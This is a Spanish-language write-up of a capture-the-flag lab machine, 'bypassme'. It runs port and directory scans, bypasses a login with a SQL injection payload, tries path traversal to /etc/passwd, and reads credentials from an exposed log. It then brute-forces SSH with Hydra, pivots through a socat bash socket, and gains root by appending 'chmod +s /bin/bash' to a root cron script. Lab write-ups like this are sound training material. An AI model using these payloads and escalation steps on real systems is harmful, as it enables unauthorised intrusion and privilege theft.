***
## Maquina bypassme **✓**
primero se hizo la face de reconocimiento, numeracion de puertos, y servicios con la herramienta nmap

```bash
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 b4:a8:42:e7:2b:2f:7a:f9:50:bd:6d:31:8e:36:54:7b (ECDSA)
|_  256 c0:ff:28:31:a3:0b:1a:3d:c3:5f:83:1b:3c:44:28:32 (ED25519)
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
| http-title: Login Panel
|_Requested resource was login.php
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-server-header: Apache/2.4.58 (Ubuntu)
MAC Address: 02:42:AC:11:00:02 (Unknown)q
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sat Jun 14 09:43:53 2025 -- 1 IP address (1 host up) scanned in 8.22 seconds

        [*] Dirección IP: 172.17.0.2
        [*] Puertos abiertos: 22,80

```

Si vamos al navegador para ver el puerto 80 que nos muestra, nos muestra que tiene un login con la tecnologia php
![[Pasted image 20250614100640.png]]

usamos la herramienta **dirsearch** es un escáner de directorios para aplicaciones web (diseñado en Python), que ayudara a un hacker ético a búscar información de un sitio web, haciendo fuerza bruta sobre la estructura del mismo (directorios y archivos).  
  
Dirsearch es una sustituta perfecta a la herramienta DirBuster de OWASP, ya que cumple la misma función.  
  
Es compatible con sistemas operativos Linux, Windows y macOS.
  
Como se ha comentado, dirsearch emplea fuerza bruta, para lo que utiliza por defecto una base de datos incluida, con más de 6600 palabras.  
Además de esto y como en todas las herramientas que utilizan fuerza bruta, se pueden utilizar diccionarios prediseñados, por nosotros mismos u otros y el éxito dependerá en parte en las dimensiones y la calidad de los mismos.  
  
Algunas de las características y funcionalidades de Dirbuster son:  

- Permite la configuración de múltiples extensiones de archivos (.php, .html, .asp, etc).
- Genera reportes en formato JSON o en texto plano.
- Reconoce automáticamente páginas inválidas y falsos positivos.
- Uso aleatorio de varios User-Agent para evitar bloqueos.
- Soporte para proxy HTTP.
- Retraso entre peticiones para evadir bloqueos y sistemas de seguridad.

comando 
```bash
dirsearch -u 172.17.0.2
```

```bash

❯ cat _25-06-14_10-01-55.txt
# Dirsearch started Sat Jun 14 10:04:47 2025 as: /usr/lib/python3/dist-packages/dirsearch/dirsearch.py -u 172.17.0.2

403   275B   http://172.17.0.2/.ht_wsr.txt
403   275B   http://172.17.0.2/.htaccess.bak1
403   275B   http://172.17.0.2/.htaccess.orig
403   275B   http://172.17.0.2/.htaccess.sample
403   275B   http://172.17.0.2/.htaccess.save
403   275B   http://172.17.0.2/.htaccess_sc
403   275B   http://172.17.0.2/.htaccess_orig
403   275B   http://172.17.0.2/.htaccess_extra
403   275B   http://172.17.0.2/.htaccessBAK
403   275B   http://172.17.0.2/.htaccessOLD2
403   275B   http://172.17.0.2/.htaccessOLD
403   275B   http://172.17.0.2/.htm
403   275B   http://172.17.0.2/.html
403   275B   http://172.17.0.2/.htpasswd_test
403   275B   http://172.17.0.2/.htpasswds
403   275B   http://172.17.0.2/.httr-oauth
403   275B   http://172.17.0.2/.php
200   687B   http://172.17.0.2/login.php
403   275B   http://172.17.0.2/logs
403   275B   http://172.17.0.2/logs/
403   275B   http://172.17.0.2/logs/access.log
403   275B   http://172.17.0.2/logs/access_log
403   275B   http://172.17.0.2/logs/error.log
403   275B   http://172.17.0.2/logs/error_log
403   275B   http://172.17.0.2/logs/www-error.log
403   275B   http://172.17.0.2/logs/proxy_access_ssl_log
403   275B   http://172.17.0.2/logs/wsadmin.traceout
403   275B   http://172.17.0.2/logs/liferay.log
403   275B   http://172.17.0.2/logs/mail.log
403   275B   http://172.17.0.2/logs/errors.log
403   275B   http://172.17.0.2/logs/proxy_error_log
403   275B   http://172.17.0.2/server-status
403   275B   http://172.17.0.2/server-status/

```

se observa qeu tenesmo la ruta login se uso otras herramientas para vel el factor comun de las rutas para estar seguro, porque algunas herramientas a veces dan falsos positivos.

```bash
 dirb http://172.17.0.2/ /usr/share/seclists/Discovery/Web-Content/common.txt
```

```bash

GENERATED WORDS: 4743

---- Scanning URL: http://172.17.0.2/ ----
+ http://172.17.0.2/index.php (CODE:302|SIZE:0)
+ http://172.17.0.2/logs (CODE:403|SIZE:275)
+ http://172.17.0.2/server-status (CODE:403|SIZE:275)

-----------------
```

ahora con gobuster
```bash
gobuster dir -q --url http://172.17.0.2/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,html,txt,env  404
```

con gobuster podemos determinar que si tenemos un archivo logs 
```bash

❯ gobuster dir -q --url http://172.17.0.2/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,html,txt,env  404

/.hta                 (Status: 403) [Size: 275]
/.hta.php             (Status: 403) [Size: 275]
/.hta.env             (Status: 403) [Size: 275]
/.htaccess            (Status: 403) [Size: 275]
/.hta.txt             (Status: 403) [Size: 275]
/.hta.html            (Status: 403) [Size: 275]
/.htaccess.txt        (Status: 403) [Size: 275]
/.htaccess.html       (Status: 403) [Size: 275]
/.htaccess.env        (Status: 403) [Size: 275]
/.htpasswd            (Status: 403) [Size: 275]
/.htaccess.php        (Status: 403) [Size: 275]
/.htpasswd.php        (Status: 403) [Size: 275]
/.htpasswd.env        (Status: 403) [Size: 275]
/.htpasswd.txt        (Status: 403) [Size: 275]
/.htpasswd.html       (Status: 403) [Size: 275]
/index.php            (Status: 302) [Size: 0] [--> login.php]
/index.php            (Status: 302) [Size: 0] [--> login.php]
/login.php            (Status: 200) [Size: 1826]
/logs                 (Status: 403) [Size: 275]
/server-status        (Status: 403) [Size: 275]
/welcome.php          (Status: 302) [Size: 0] [--> index.php]
```

en login podes aprovar si tiene la vulnerabilidad inyeccion sql
primero con las crendenciales 
user:admin
pass: '1'='1

si funciono entramos al dashboard 
![[Pasted image 20250614105604.png]]

vemos la ruta que podemos encontrar 
http://172.17.0.2/index.php?page=welcome
http://172.17.0.2/index.php?page=../../../../../../../../../../../../../../../../../../../../etc/passwd/
pero vemos el msj de acceso denegado, pero si revisamos el codigo fuente podemos observer que tenemos una nota para el desarrollador de 
proteger el archivo logs.txt

![[Pasted image 20250614111024.png]]


y si vemos la ruta logs esta expuesta 
http://172.17.0.2/index.php?page=logs/logs.txt
```bash
[2024-03-29 12:04:12] ERROR: Login failed for user 'root' [2024-03-29 12:04:12] DEBUG: Trying password 'YWRtaW4xMjM=' [2024-03-29 12:04:13] ERROR: Login failed for user 'admin' [2024-03-29 12:04:14] DEBUG: Trying password 'dGVzdDEyMw==' [2024-03-29 12:04:16] ERROR: Login failed for user 'test' [2024-03-29 12:04:18] DEBUG: Login failed from IP 10.10.14.8 [2024-03-29 12:04:19] DEBUG: Login failed from IP 10.10.14.9 [2024-03-29 12:04:20] DEBUG: Login failed from IP 10.10.14.10 [2024-03-29 12:04:21] DEBUG: Login failed from IP 10.10.14.11 [2024-03-29 12:04:22] WARNING: Too many login attempts [2024-03-29 12:04:23] ERROR: Login attempt for user 'albert' [2024-03-29 12:04:24] DEBUG: Trying password 'NGxiM3J0MTIz' [2024-03-29 12:04:25] SUCCESS: Auth success for user 'albert' [2024-03-29 12:04:26] DEBUG: Session token issued: 38b2fdcbffe78b9989f3e [2024-03-29 12:04:27] DEBUG: SSH connection established from 10.10.14.8 [2024-03-29 12:04:28] DEBUG: User 'albert' added to sudo group [2024-03-29 12:04:29] DEBUG: File accessed: /var/www/html/index.php?page=welcome [2024-03-29 12:04:30] DEBUG: File accessed: /etc/passwd [2024-03-29 12:04:31] DEBUG: File accessed: /var/log/auth.log [2024-03-29 12:04:32] DEBUG: File accessed: /var/www/html/login.php [2024-03-29 12:04:33] DEBUG: File accessed: /var/www/html/logs/logs.txt [2024-03-29 12:04:34] WARNING: Potential exposure of file logs.txt [2024-03-29 12:04:35] WARNING: logs.txt contains sensitive authentication data [2024-03-29 12:04:36] [!!!] SECURITY ALERT: logs/logs.txt is PUBLICLY EXPOSED [2024-03-29 12:04:37] [!!!] Use this file with caution credentials may be compromised
```

ya ordenado con un extesion llamada json lite selecionando la opcion showsource no da este resultado
![[Pasted image 20250614113908.png]]

todo la info  se guardo en archivo passwd para luego filtrar los posibles usurios, contrasenas
con los comando para filtrar

```bash
grep -oP "user '\K[^']+" passwd
```

contra
```bash
grep -oP "password '\K[^']+" passwd
```

se procede a romper la contraseña con hydra 
```bash
hydra -L user -P pass ssh://172.17.0.2
```

```bash
hydra -L user -P pass ssh://172.17.0.2
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2025-06-14 11:47:50
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 15 tasks per 1 server, overall 15 tasks, 15 login tries (l:5/p:3), ~1 try per task
[DATA] attacking ssh://172.17.0.2:22/
[22][ssh] host: 172.17.0.2   login: albert   password: NGxiM3J0MTIz
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2025-06-14 11:47:54

```

Nos logeamos con ssh 
```bash

❯ ssh albert@172.17.0.2
The authenticity of host '172.17.0.2 (172.17.0.2)' can't be established.
ED25519 key fingerprint is SHA256:rUpgPjtTYpV6uBMQ/GoO0svFpcy1Pk28f8OwrP9uCkQ.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '172.17.0.2' (ED25519) to the list of known hosts.
albert@172.17.0.2's password:
Welcome to Ubuntu 24.04.2 LTS (GNU/Linux 6.1.0-29-amd64 x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.
Last login: Thu May 22 13:43:28 2025 from 172.17.0.1
albert@71e2f0d35425:~$
```

para la escalda de privilegios se observa que tenemos un tarea con el usuario conx que escucha una bash
```bash

albert@71e2f0d35425:/$ ps aux | cat
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.0  0.0   4324  3424 ?        Ss   09:40   0:00 /bin/bash /etc/.start_services
root          24  0.0  0.1 203464 22024 ?        Ss   09:40   0:00 /usr/sbin/apache2 -k start
root          44  0.0  0.0  12020  4308 ?        Ss   09:40   0:00 sshd: /usr/sbin/sshd [listener] 0 of 10-100 startups
root          50  0.0  0.0   3808  1864 ?        Ss   09:40   0:00 /usr/sbin/cron -P
conx          54  0.0  0.0   9288  2544 ?        S    09:40   0:00 socat UNIX-LISTEN:/home/conx/.cache/.sock,fork EXEC:/bin/bash
root          57  0.0  0.0   2728  1184 ?        S    09:40   0:00 tail -f /dev/null
www-data     780  0.0  0.0 203964 16212 ?        S    11:04   0:00 /usr/sbin/apache2 -k start
www-data     781  0.0  0.1 204132 17052 ?        S    11:04   0:00 /usr/sbin/apache2 -k start
www-data     782  0.0  0.1 204132 16548 ?        S    11:04   0:00 /usr/sbin/apache2 -k start
www-data     783  0.0  0.1 204132 16544 ?        S    11:04   0:00 /usr/sbin/apache2 -k start
www-data     785  0.0  0.0 203964 16212 ?        S    11:04   0:00 /usr/sbin/apache2 -k start
www-data     786  0.0  0.1 204132 16548 ?        S    11:04   0:00 /usr/sbin/apache2 -k start
www-data     787  0.0  0.1 204132 16548 ?        S    11:04   0:00 /usr/sbin/apache2 -k start
www-data     789  0.0  0.1 204132 16720 ?        S    11:04   0:00 /usr/sbin/apache2 -k start
www-data     791  0.0  0.0 203956 14496 ?        S    11:04   0:00 /usr/sbin/apache2 -k start
www-data     793  0.0  0.0 203964 16212 ?        S    11:04   0:00 /usr/sbin/apache2 -k start
root        1196  0.0  0.0  14432 10432 ?        Ss   11:50   0:00 sshd: albert [priv]
albert      1207  0.1  0.0  14692  6852 ?        S    11:50   0:00 sshd: albert@pts/0
albert      1208  0.0  0.0   5016  4332 pts/0    Ss   11:50   0:00 -bash
albert      1306  100  0.0   8280  4256 pts/0    R+   12:03   0:00 ps aux
albert      1307  0.0  0.0   3268  1100 pts/0    S+   12:03   0:00 cat

```

para conectarnos con una shell /bin/bash atravez del soccccket, ejecutamos el siguiente comando 
```bash
socat - UNIX-CONNECT:/home/conx/.cache/.sock
```

como estoy usando tmux 

```bash
socat -d -d STDIO UNIX-CONNECT:/home/conx/.cache/.sock
```

nos dirigimos a la directorio /etc/cron.d

```bash

2025/06/14 13:30:32 socat[2045] N write(5, 0x5637d4742000, 3) completed
cd /etc/cron.d
2025/06/14 13:30:53 socat[2045] N write(5, 0x5637d4742000, 15) completed
ls
2025/06/14 13:30:56 socat[2045] N write(5, 0x5637d4742000, 3) completed
backup-cron
e2scrub_all
php

```

Esto indica que se está ejecutando el script `/var/backups/backup.sh` como usuario `root`. Por lo que cambiaremos el contenido del script para dar permisos SUID al binario `/bin/bash`.

dentro del direcctorio para ser root con los comandos:

```bash
echo 'chmod +s /bin/bash' >> /var/backups/backup.sh
ls -la /bin/bash
ls -la /bin/bash
/bin/bash/ -p
id
whoami
```

somos root
